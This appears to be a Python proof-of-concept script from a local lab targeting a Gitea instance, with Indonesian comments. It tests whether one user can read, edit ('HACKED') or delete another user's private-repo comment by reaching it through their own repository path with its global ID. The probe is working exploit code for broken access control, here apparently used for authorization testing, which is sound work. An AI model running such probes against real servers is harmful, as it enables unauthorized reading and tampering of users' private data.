import sys,json,base64,secrets,urllib.request
sys.path.insert(0,"D:/labs/pagar-akses/target-gitea"); import gitea
def auth(u,p): return "Basic "+base64.b64encode(f"{u}:{p}".encode()).decode()
A=auth("pauser","Lab-pa-123456"); V=auth("pbuser","Lab-pb-123456")
def req(B,m,path,body=None,a=None):
    h={}; data=None
    if body is not None: data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    if a: h["Authorization"]=a
    r=urllib.request.Request(B+path,data,h,method=m)
    try: x=urllib.request.urlopen(r,timeout=15); return x.status,x.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
with gitea.nyala() as B:
    R="RAHASIA"+secrets.token_hex(6)
    # B: repo privat + isu + komentar (tanda di komentar)
    req(B,"POST","/api/v1/user/repos",{"name":"vb","description":"x","private":True,"auto_init":False},V)
    req(B,"POST","/api/v1/repos/pbuser/vb/issues",{"title":"t","body":"b"},V)
    st,b=req(B,"POST","/api/v1/repos/pbuser/vb/issues/1/comments",{"body":R},V)
    cid=json.loads(b)["id"]; print("B komentar id global:",cid,"status",st)
    # A: repo+isu sendiri (konteks induk milik A)
    req(B,"POST","/api/v1/user/repos",{"name":"va","description":"x","private":True,"auto_init":False},A)
    req(B,"POST","/api/v1/repos/pauser/va/issues",{"title":"t","body":"b"},A)
    print("--- A pakai REPO SENDIRI + id komentar GLOBAL milik B ---")
    for lab,(m,p,body) in {
      "GET  comment(idglobal)": ("GET",   f"/api/v1/repos/pauser/va/issues/comments/{cid}", None),
      "PATCH comment(idglobal)":("PATCH", f"/api/v1/repos/pauser/va/issues/comments/{cid}", {"body":"HACKED"+R}),
      "DELETE comment(idglobal)":("DELETE",f"/api/v1/repos/pauser/va/issues/comments/{cid}", None),
      "GET reactions(idglobal)": ("GET",   f"/api/v1/repos/pauser/va/issues/comments/{cid}/reactions", None),
    }.items():
        st,bb=req(B,m,p,body,A); print(f"  {lab:26} {st}  bocor={R.encode() in bb}")
    # cek komentar B masih utuh (apakah PATCH/DELETE A berpengaruh)
    st,bb=req(B,"GET",f"/api/v1/repos/pbuser/vb/issues/comments/{cid}",None,V)
    print(f"  kontrol: komentar B kini {st} bocor(R)={R.encode() in bb} HACKED={b'HACKED' in bb}")
